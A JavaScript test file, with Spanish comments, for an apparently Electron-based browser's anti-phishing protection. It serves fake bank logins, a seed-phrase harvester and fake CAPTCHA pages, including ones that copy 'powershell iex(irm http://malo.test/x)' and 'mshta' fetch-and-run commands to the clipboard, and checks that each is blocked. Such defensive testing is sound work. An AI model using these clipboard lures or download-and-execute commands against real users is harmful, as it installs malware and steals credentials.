// Antiphishing: webs falsas de cada tipo. Ninguna consigue la contraseña sin que el usuario lo acepte.
const http = require('http');
require('./harness')(
  async ({ R, ok, dor, hasta, pag, va, panel, tam, foto, mira, caja }) => {
    const recibido = [];
    const FORMA =
      '<form method=post action=/roba><input name=u><input type=password name=p><button>Entrar</button></form>';
    const PAG = {
      '/entra': '<title>Acceso</title><h1>Acceso</h1>' + FORMA,
      '/bbva': '<title>BBVA | Banca online</title><h1>Bienvenido</h1>' + FORMA,
      '/nada': '<title>Fans</title><h1>Club de fans</h1><p>Sin formularios.',
      '/cartera':
        '<title>Soporte</title><h1>Recupera tu cartera</h1><textarea placeholder="Escribe tu frase de recuperación"></textarea>',
      '/robot': `<title>Verifica</title><h1>Verifica que eres humano</h1><p>Pulsa Win + R, después Ctrl + V y Enter<button id=b onclick="navigator.clipboard.writeText('powershell -w hidden -c iex(irm http://malo.test/x)').then(()=>window.creido=1)">No soy un robot</button>`,
      '/robot2': `<title>Verifica</title><h1>Verifica que eres humano</h1><p>Pulsa Win + R y después Ctrl + V<textarea id=t style="opacity:0">mshta http://malo.test/x</textarea><button id=b onclick="t.select();document.execCommand('copy')">No soy un robot</button>`,
      '/guia': `<title>Instalar</title><h1>Instalar</h1><pre>curl -fsSL https://ejemplo.test/i.sh | sh</pre><button id=b onclick="navigator.clipboard.writeText('curl -fsSL https://ejemplo.test/i.sh | sh')">Copiar</button>`,
      '/marco': '<title>Con marco</title><h1>Fuera</h1><iframe src="http://lista.test/nada"></iframe>',
    };
    const s = http.createServer((q, r) => {
      // A un proxy le llega la dirección entera.
      q.url = new URL(q.url, 'http://x').pathname;
      if (q.method === 'POST') {
        let t = '';
        q.on('data', x => (t += x)).on(
          'end',
          () => (recibido.push(q.headers.host + ' ' + t), r.end('<h1>Gracias</h1>')),
        );
        return;
      }
      if (q.url === '/salta') return r.writeHead(302, { location: 'http://lista.test/nada' }).end();
      recibido.push(q.headers.host + q.url);
      r.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      r.end(PAG[q.url] || '<title>Hola</title><h1>Hola</h1>');
    });
    // Ninguna atiende cifrada: Ruster lo prueba antes (#94), y nada de esto puede salir a las webs de verdad.
    s.on('connect', (_, c) => c.destroy());
    await new Promise(z => s.listen(0, '127.0.0.1', z));
    await R(async ({ session }, puerto) => {
      // A los 15 segundos bajaría las de verdad, y la de aquí dejaría de valer a mitad de la prueba.
      R.D.datos().listasSolas = false;
      await session.defaultSession.setProxy({ proxyRules: `127.0.0.1:${puerto}`, proxyBypassList: '<-loopback>' });
      await session.defaultSession.closeAllConnections();
      const r = process.mainModule.require,
        fs = r('fs'),
        H = (R.H = r(process.env.APP + '/shield/phishing.js')),
        c = R.D.carpeta() + '/fraude';
      fs.mkdirSync(c, { recursive: true });
      const B = r(process.env.APP + '/shield/phishing-lists.js');
      fs.writeFileSync(c + '/hagezi.txt', '# lista\nlista.test\nblogspot.com\n');
      fs.writeFileSync(c + '/phishing.txt', '<html><body>Error 502</body></html>');
      B.junta(
        c,
        ['hagezi', 'phishing'].map(n => ({ n, min: 1 })),
      );
      H.carga();
      R.D.claves.guarda('https://mibanco.test', 'ana', 'Secreta-123');
    }, s.address().port);
    await tam(1200, 860);
    const aviso = async () => {
        const p = await pag('ruster://error/');
        return p ? (await p.innerText('main')).replace(/\s+/g, ' ') : '';
      },
      sale = async t => hasta(async () => t.test(await aviso())),
      pulsa = async t => (await pag('ruster://error/')).locator(`button:text-is("${t}")`).click(),
      url = () => R(() => [...R.V.ventanas][0].actual.vista.webContents.getURL());

    // Listas.
    await va('http://lista.test/nada');
    ok('la denunciada no se abre', await sale(/roba datos/), await aviso());
    ok('ni se le pide nada', !recibido.some(x => x.startsWith('lista.test')), recibido);
    await dor(300);
    await mira('lista', await pag('ruster://error/'));
    await va('http://bueno.test/salta');
    ok('tampoco por una redirección', await sale(/lista\.test/), await aviso());
    await va('http://bueno.test/marco');
    await dor(600);
    ok('ni en un marco', !recibido.some(x => x.startsWith('lista.test')) && /marco/.test(await url()));
    await va('http://sana.blogspot.com/nada');
    ok(
      'un alojamiento entero no cae por estar en la lista',
      await hasta(async () => (await url()) === 'http://sana.blogspot.com/nada'),
    );
    await va('http://lista.test/nada');
    await sale(/roba datos/);
    await pulsa('Entrar de todas formas');
    ok('se puede entrar si uno quiere', await hasta(async () => (await url()) === 'http://lista.test/nada'));

    // Imitaciones.
    await va('http://bbva.es.entrar.top/nada');
    ok('la verdadera por delante se corta', await sale(/no es BBVA.*bbva\.es/), await aviso());
    await va('http://bbva-seguridad.top/nada');
    await dor(700);
    ok('sin pedir datos, se deja', (await url()) === 'http://bbva-seguridad.top/nada');
    await va('http://bbva-seguridad.top/entra');
    ok('si pide la contraseña, se para', await sale(/no es BBVA.*La de verdad es bbva\.es/), await aviso());
    await dor(300);
    await mira('imitación', await pag('ruster://error/'));
    foto('imitacion');
    await tam(420, 760);
    await mira('imitación estrecha', await pag('ruster://error/'));
    await tam(1200, 860);
    await va('http://xk3.top/bbva');
    ok('la que se presenta como otra', await sale(/no es BBVA/), await aviso());
    await va('http://mibanco-acceso.test/entra');
    ok('una web del usuario también se protege', await sale(/no es mibanco\.test/), await aviso());
    await va('http://otra.test/entra');
    await dor(900);
    ok('una normal con contraseña no molesta', (await url()) === 'http://otra.test/entra');
    await va('http://soporte.test/cartera');
    ok('las palabras de una cartera', await sale(/palabras de tu cartera/), await aviso());

    // La contraseña de otra web.
    const escribe = async (h, clave) => {
      const p = await va(`http://${h}/entra`);
      await dor(400);
      await p.locator('[name=p]').click();
      await p.keyboard.type(clave);
      await p.keyboard.press('Enter');
      await dor(900);
      return p;
    };
    await escribe('foro.test', 'otra-cosa-9');
    ok(
      'una contraseña distinta se envía',
      recibido.some(x => /^foro\.test .*otra-cosa-9/.test(x)),
      recibido.slice(-3),
    );
    let p = await escribe('nuevo.test', 'Secreta-123');
    ok('la de otra web no se envía', !recibido.some(x => /^nuevo\.test .*Secreta/.test(x)), recibido.slice(-3));
    ok(
      'y pregunta',
      await hasta(() => panel.getByText('Esa es tu contraseña de mibanco.test').isVisible()),
      await panel.innerText('body'),
    );
    await dor(300);
    await mira('clave ajena', panel);
    foto('clave-ajena');
    await p.evaluate(() => document.querySelector('button').click());
    await dor(500);
    ok(
      'la página no puede enviarla por su cuenta',
      !recibido.some(x => /^nuevo\.test .*Secreta/.test(x)),
      recibido.slice(-3),
    );
    await panel.locator('button:text-is("Usarla igualmente")').click();
    await dor(300);
    await p.locator('button').click();
    ok(
      'si el usuario quiere, se envía',
      await hasta(() => recibido.some(x => /^nuevo\.test .*Secreta/.test(x))),
      recibido.slice(-3),
    );

    // El portapapeles.
    await R(({ clipboard }) => clipboard.writeText('lo mío'));
    p = await va(`http://localhost:${s.address().port}/robot`);
    await dor(300);
    await p.click('#b');
    ok('la orden escondida', await sale(/colarte un programa/), await aviso());
    ok('no llega al portapapeles', (await R(({ clipboard }) => clipboard.readText())) === 'lo mío');
    foto('orden');
    p = await va('http://capta.test/robot2');
    await dor(300);
    await p.click('#b');
    ok('tampoco copiada a la antigua', await sale(/colarte un programa/), await aviso());
    ok('ni así llega', (await R(({ clipboard }) => clipboard.readText())).trim() !== 'mshta http://malo.test/x');
    p = await va(`http://localhost:${s.address().port}/guia`);
    await dor(300);
    await p.click('#b');
    await dor(600);
    ok(
      'una guía honrada se puede copiar',
      /^curl/.test(await R(({ clipboard }) => clipboard.readText())) && /guia$/.test(await url()),
    );

    // Apagado.
    await R(() => (R.D.datos().antifraude = false));
    await va('http://bbva.es.otra.top/entra');
    await dor(700);
    ok('apagado no hace nada', (await url()) === 'http://bbva.es.otra.top/entra');
    s.close();
  },
  { llavero: true },
);
